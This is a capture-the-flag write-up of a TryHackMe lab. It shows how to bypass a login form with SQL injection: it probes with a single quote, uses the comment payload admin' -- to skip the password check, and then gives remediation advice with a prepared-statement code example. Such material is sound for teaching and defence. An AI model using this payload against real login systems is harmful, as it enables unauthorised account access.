 01 — SQL Injection: Login Bypass

Category: Web Exploitation  
Difficulty: Easy  
Platform: TryHackMe  
Tools: Burp Suite, Browser DevTools



##  Objective

Bypass a login form protected by a back-end SQL query using a classic SQL injection payload.


## 🔍 Reconnaissance

Navigating to the target web application reveals a simple login form with `username` and `password` fields. No CAPTCHA, no rate limiting visible.

Inspecting the page source shows a standard HTML form submitting via POST to `/login`.



 Understanding the Vulnerability

The back-end login query likely looks something like this:

```sql
SELECT * FROM users WHERE username = '$username' AND password = '$password';


If user input is not sanitised, we can manipulate the query logic directly.



##  Exploitation

### Step 1 — Test for injection

Enter a single quote `'` in the username field. The application returns a SQL error, confirming it is vulnerable.


username: '
password: anything


Response: `You have an error in your SQL syntax...`

### Step 2 — Craft the bypass payload

Use a classic comment-based bypass:

username: admin' --
password: anything

This transforms the query into:

```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = 'anything';


The `--` comments out the password check entirely, so the query only validates the username.

 Step 3 — Login as admin

Submit the payload. The application logs us in as `admin` without knowing the password.


 🚩 Flag


THM{sql_1nj3ct10n_byp4ss}


 Remediation

| Issue             | Fix |

| Unsanitised input | Use **prepared statements / parameterised queries** |
| Verbose SQL errors | Disable error display in production |
| No rate limiting | Implement login attempt throttling |

Secure code example (PHP PDO):

```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->execute([$username, $password]);

 Key Takeaways

- Never trust user input — always sanitise and validate
- Prepared statements completely eliminate SQL injection risk
- Error messages should never reveal database structure to end users
- Always test login forms for injection as a first step in web assessments

